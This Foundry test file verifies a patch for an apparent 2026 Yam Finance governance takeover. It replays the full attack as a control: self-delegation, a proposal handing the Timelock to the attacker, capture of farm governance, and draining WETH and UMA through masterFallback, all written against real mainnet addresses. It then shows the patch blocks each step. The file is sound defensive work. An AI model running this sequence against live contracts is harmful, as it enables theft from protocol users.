// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Yam Finance (Sep 2026) dormant-DAO takeover.
//
// The fix (patch/fix.diff), two parts:
//  1. YamGovernorAlpha: quorumVotes() / proposalThreshold() return 4% / 1% of yam.initSupply()
//     (what their comments say) instead of the 2020 constants 200000e24 / 50000e24, which at the
//     fork block are only 3.30% / 0.82% of the vote supply. The attacker's 3.33% no longer reaches
//     quorum, so proposal #45 is Defeated and the Timelock is never handed over.
//  2. UMAFarmingMar / UMAFarmingFeb: masterFallback() always reverts, so even a captured gov can
//     move farm tokens only to the reserves via _getTokenFromHere. This is the part the Playground
//     replay (which starts after the takeover) shows.
// The patched runtimes in patch/runtime/<address>.hex are the patched sources compiled with each
// contract's exact on-chain settings by crypto-training's scripts/build-poc-patch.mjs: the same
// bytes the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2026-09-YamFinance_exp -vv

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
}

interface IYAM {
    function delegate(address delegatee) external;
    function getCurrentVotes(address account) external view returns (uint256);
    function getPriorVotes(address account, uint256 blockNumber) external view returns (uint256);
    function initSupply() external view returns (uint256);
}

interface IGovernorAlpha {
    function propose(
        address[] memory targets,
        uint256[] memory values,
        string[] memory signatures,
        bytes[] memory calldatas,
        string memory description
    ) external returns (uint256);
    function castVote(uint256 proposalId, bool support) external;
    function queue(uint256 proposalId) external;
    function execute(uint256 proposalId) external payable;
    function state(uint256 proposalId) external view returns (uint8);
    function quorumVotes() external view returns (uint256);
    function proposalThreshold() external view returns (uint256);
    function votingPeriod() external view returns (uint256);
    function proposals(uint256)
        external
        view
        returns (
            uint256 id,
            address proposer,
            uint256 eta,
            uint256 startBlock,
            uint256 endBlock,
            uint256 forVotes,
            uint256 againstVotes,
            bool canceled,
            bool executed
        );
}

interface ITimelock {
    function admin() external view returns (address);
    function pendingAdmin() external view returns (address);
    function delay() external view returns (uint256);
    function acceptAdmin() external;
    function queueTransaction(address target, uint256 value, string memory signature, bytes memory data, uint256 eta)
        external
        returns (bytes32);
    function executeTransaction(address target, uint256 value, string memory signature, bytes memory data, uint256 eta)
        external
        payable
        returns (bytes memory);
}

interface IUMAFarming {
    function gov() external view returns (address);
    function _setPendingGov(address who) external;
    function _acceptGov() external;
    function _settleExpired() external;
    function masterFallback(address target, bytes memory data) external;
    function _getTokenFromHere(address token) external;
}

contract YamFinancePatchTest is Test {
    address constant ATTACKER = 0x26881EacC00Bcccd7c4ebE14BD7840dD989Bf982;
    IGovernorAlpha constant GOV = IGovernorAlpha(0x2DA253835967D6E721C6c077157F9c9742934aeA);
    ITimelock constant TIMELOCK = ITimelock(0x8b4f1616751117C38a0f84F9A146cca191ea3EC5);
    IYAM constant YAM = IYAM(0x0AaCfbeC6a24756c20D41914F2caba817C0d8521);
    IUMAFarming constant MAR = IUMAFarming(0xffb607418dBEaB7A888e079A34Be28A30d8E1DE2);
    IUMAFarming constant FEB = IUMAFarming(0xc0AE1e1e172ECD4C56fD8043FD5Afe5a473E9835);
    IERC20 constant WETH = IERC20(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
    IERC20 constant UMA = IERC20(0x04Fa0d235C4abf4BcF4787aF4CF447DE572eF828);
    address constant RESERVES = 0x97990B693835da58A281636296D2Bf02787DEa17; // UMAFarming* RESERVES constant

    string constant GOV_RUNTIME = "patch/runtime/0x2da253835967d6e721c6c077157f9c9742934aea.hex";
    string constant MAR_RUNTIME = "patch/runtime/0xffb607418dbeab7a888e079a34be28a30d8e1de2.hex";
    string constant FEB_RUNTIME = "patch/runtime/0xc0ae1e1e172ecd4c56fd8043fd5afe5a473e9835.hex";

    // YAM initSupply (YAMTokenStorage slot 12) at block 25,884,984, read from public archive nodes.
    // The sparse anvil_state.json never captured it (the original code does not read it).
    uint256 constant INIT_SUPPLY_AT_FORK = 0x4c8612a95e47eb62de8f872746; // 6.0628e30
    uint256 constant DRAIN_TS = 1789250403; // the Playground replay's timestamp (past the uGAS EMP expiry)

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 25884984);
        vm.store(address(YAM), bytes32(uint256(12)), bytes32(INIT_SUPPLY_AT_FORK));
        assertEq(YAM.initSupply(), INIT_SUPPLY_AT_FORK);
    }

    function _applyPatch() internal {
        vm.etch(address(GOV), vm.parseBytes(vm.trim(vm.readFile(GOV_RUNTIME))));
        vm.etch(address(MAR), vm.parseBytes(vm.trim(vm.readFile(MAR_RUNTIME))));
        vm.etch(address(FEB), vm.parseBytes(vm.trim(vm.readFile(FEB_RUNTIME))));
    }

    // ---- the attack from test/YamFinance_exp.sol, split into steps ----

    /// self-delegate, propose #45 (setPendingAdmin(attacker) on the Timelock), cast the only vote,
    /// roll past the voting period. Caller must be pranked as ATTACKER.
    function _proposeAndVote() internal returns (uint256 proposalId) {
        YAM.delegate(ATTACKER);
        vm.roll(block.number + 2);

        address[] memory targets = new address[](1);
        uint256[] memory values = new uint256[](1);
        string[] memory sigs = new string[](1);
        bytes[] memory calldatas = new bytes[](1);
        targets[0] = address(TIMELOCK);
        sigs[0] = "setPendingAdmin(address)";
        calldatas[0] = abi.encode(ATTACKER);
        proposalId = GOV.propose(targets, values, sigs, calldatas, "0x");

        vm.roll(block.number + 2);
        GOV.castVote(proposalId, true);
        vm.roll(block.number + GOV.votingPeriod() + 1);
    }

    function _timelockDo(address target, string memory signature, bytes memory data) internal {
        uint256 eta = block.timestamp + TIMELOCK.delay();
        TIMELOCK.queueTransaction(target, 0, signature, data, eta);
        vm.warp(eta + 1);
        TIMELOCK.executeTransaction(target, 0, signature, data, eta);
    }

    /// The rest of the original attack once #45 has Succeeded.
    function _takeOverAndDrain(uint256 proposalId) internal {
        GOV.queue(proposalId);
        vm.warp(block.timestamp + 432000 + 1);
        GOV.execute(proposalId);
        TIMELOCK.acceptAdmin();
        _timelockDo(address(TIMELOCK), "setDelay(uint256)", abi.encode(uint256(43200)));
        _timelockDo(address(MAR), "_setPendingGov(address)", abi.encode(ATTACKER));
        _timelockDo(address(FEB), "_setPendingGov(address)", abi.encode(ATTACKER));
        MAR._acceptGov();
        FEB._acceptGov();
        MAR._settleExpired();
        MAR.masterFallback(
            address(WETH), abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, WETH.balanceOf(address(MAR)))
        );
        MAR.masterFallback(
            address(UMA), abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, UMA.balanceOf(address(MAR)))
        );
        FEB._settleExpired();
        FEB.masterFallback(
            address(WETH), abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, WETH.balanceOf(address(FEB)))
        );
    }

    /// Control: on the original code the attacker's 3.33% passes #45 alone and the farms are drained.
    function test_vulnerable_governanceTakeoverDrainsFarms() public {
        uint256 wethBefore = WETH.balanceOf(ATTACKER);
        uint256 umaBefore = UMA.balanceOf(ATTACKER);
        vm.startPrank(ATTACKER);
        uint256 id = _proposeAndVote();
        assertEq(GOV.state(id), 4, "Succeeded");
        _takeOverAndDrain(id);
        vm.stopPrank();
        uint256 wethGained = WETH.balanceOf(ATTACKER) - wethBefore;
        uint256 umaGained = UMA.balanceOf(ATTACKER) - umaBefore;
        emit log_named_uint("vulnerable: quorumVotes()", GOV.quorumVotes());
        emit log_named_decimal_uint("vulnerable: WETH drained to attacker", wethGained, 18);
        emit log_named_decimal_uint("vulnerable: UMA drained to attacker", umaGained, 18);
        assertGt(wethGained, 48 ether, "vulnerable farms should be drained");
        assertEq(TIMELOCK.admin(), ATTACKER);
    }

    /// The same attack on the patched code: #45 is Defeated, the Timelock and farms stay put.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 quorum = GOV.quorumVotes();
        assertEq(quorum, INIT_SUPPLY_AT_FORK * 4 / 100, "quorum = 4% of initSupply");
        assertEq(GOV.proposalThreshold(), INIT_SUPPLY_AT_FORK / 100, "threshold = 1% of initSupply");

        uint256 wethBefore = WETH.balanceOf(ATTACKER);
        uint256 marWeth = WETH.balanceOf(address(MAR));
        uint256 marUma = UMA.balanceOf(address(MAR));
        uint256 febWeth = WETH.balanceOf(address(FEB));

        vm.startPrank(ATTACKER);
        uint256 id = _proposeAndVote(); // proposing still works: 3.33% > 1% threshold
        (,,,,, uint256 forVotes, uint256 againstVotes,,) = GOV.proposals(id);
        emit log_named_uint("patched: quorumVotes()", quorum);
        emit log_named_uint("patched: forVotes (attacker alone)", forVotes);
        assertEq(againstVotes, 0);
        assertLt(forVotes, quorum, "the attacker's stake is below the 4% quorum");
        assertEq(GOV.state(id), 3, "Defeated");

        vm.expectRevert("GovernorAlpha::queue: proposal can only be queued if it is succeeded");
        GOV.queue(id);
        vm.stopPrank();

        assertEq(TIMELOCK.admin(), address(GOV), "governor is still the Timelock admin");
        assertEq(TIMELOCK.pendingAdmin(), address(0), "no pending admin");
        assertEq(MAR.gov(), address(TIMELOCK), "MAR gov unchanged");
        assertEq(FEB.gov(), address(TIMELOCK), "FEB gov unchanged");
        assertEq(WETH.balanceOf(ATTACKER), wethBefore, "attacker gains no WETH");
        assertEq(WETH.balanceOf(address(MAR)), marWeth, "MAR keeps its WETH");
        assertEq(UMA.balanceOf(address(MAR)), marUma, "MAR keeps its UMA");
        assertEq(WETH.balanceOf(address(FEB)), febWeth, "FEB keeps its WETH");
    }

    /// The Playground's model (takeover already complete, attacker is gov): masterFallback
    /// reverts, and gov's legitimate sweep still works but can only reach the reserves.
    function test_patched_capturedGovCanOnlySweepToReserves() public {
        _applyPatch();
        vm.warp(DRAIN_TS);
        vm.prank(address(TIMELOCK));
        MAR._setPendingGov(ATTACKER);
        vm.prank(address(TIMELOCK));
        FEB._setPendingGov(ATTACKER);

        uint256 wethBefore = WETH.balanceOf(ATTACKER);
        uint256 umaBefore = UMA.balanceOf(ATTACKER);
        uint256 reservesBefore = WETH.balanceOf(RESERVES);

        vm.startPrank(ATTACKER);
        MAR._acceptGov();
        FEB._acceptGov();
        MAR._settleExpired(); // unchanged: collateral is released into the farm
        uint256 marWeth = WETH.balanceOf(address(MAR));
        uint256 marUma = UMA.balanceOf(address(MAR));
        vm.expectRevert("masterFallback: disabled, use _getTokenFromHere");
        MAR.masterFallback(address(WETH), abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, marWeth));
        vm.expectRevert("masterFallback: disabled, use _getTokenFromHere");
        MAR.masterFallback(address(UMA), abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, marUma));
        FEB._settleExpired();
        uint256 febWeth = WETH.balanceOf(address(FEB));
        vm.expectRevert("masterFallback: disabled, use _getTokenFromHere");
        FEB.masterFallback(address(WETH), abi.encodeWithSignature("transfer(address,uint256)", ATTACKER, febWeth));

        // The remaining gov exit path sends everything to the fixed reserves address.
        MAR._getTokenFromHere(address(WETH));
        FEB._getTokenFromHere(address(WETH));
        vm.stopPrank();

        emit log_named_decimal_uint("patched: WETH settled into MAR", marWeth, 18);
        emit log_named_decimal_uint("patched: WETH settled into FEB", febWeth, 18);
        emit log_named_decimal_uint("patched: WETH swept to RESERVES", WETH.balanceOf(RESERVES) - reservesBefore, 18);
        assertGt(marWeth + febWeth, 48 ether, "the farms still settle their collateral");
        assertEq(WETH.balanceOf(RESERVES) - reservesBefore, marWeth + febWeth, "sweep reaches the reserves");
        assertEq(WETH.balanceOf(ATTACKER), wethBefore, "attacker gets no WETH");
        assertEq(UMA.balanceOf(ATTACKER), umaBefore, "attacker gets no UMA");
    }

    /// Governance still works: a proposal whose for-votes reach 4% of supply passes, queues and
    /// executes. A second voter's 1% is supplied with vm.mockCall on YAM.getPriorVotes (the sparse
    /// fork state holds no other delegated holder); the attacker's real 3.33% does the rest.
    function test_patched_proposalReachingQuorumStillExecutes() public {
        _applyPatch();
        address voter = makeAddr("honestVoter");

        vm.startPrank(ATTACKER);
        YAM.delegate(ATTACKER);
        vm.roll(block.number + 2);
        address[] memory targets = new address[](1);
        uint256[] memory values = new uint256[](1);
        string[] memory sigs = new string[](1);
        bytes[] memory calldatas = new bytes[](1);
        targets[0] = address(TIMELOCK);
        sigs[0] = "setDelay(uint256)";
        calldatas[0] = abi.encode(uint256(432000)); // a harmless self-call: keep the 5-day delay
        uint256 id = GOV.propose(targets, values, sigs, calldatas, "keep delay");
        vm.stopPrank();

        (,,, uint256 startBlock,,,,,) = GOV.proposals(id);
        vm.mockCall(
            address(YAM),
            abi.encodeWithSelector(IYAM.getPriorVotes.selector, voter, startBlock),
            abi.encode(INIT_SUPPLY_AT_FORK / 100)
        );

        vm.roll(block.number + 2);
        vm.prank(ATTACKER);
        GOV.castVote(id, true);
        vm.prank(voter);
        GOV.castVote(id, true);
        vm.roll(block.number + GOV.votingPeriod() + 1);

        (,,,,, uint256 forVotes,,,) = GOV.proposals(id);
        emit log_named_uint("patched: forVotes (attacker + 1% voter)", forVotes);
        assertGe(forVotes, GOV.quorumVotes());
        assertEq(GOV.state(id), 4, "Succeeded");
        GOV.queue(id);
        vm.warp(block.timestamp + 432000 + 1);
        GOV.execute(id);
        assertEq(GOV.state(id), 7, "Executed");
        assertEq(TIMELOCK.admin(), address(GOV));
        assertEq(TIMELOCK.delay(), 432000);
    }
}
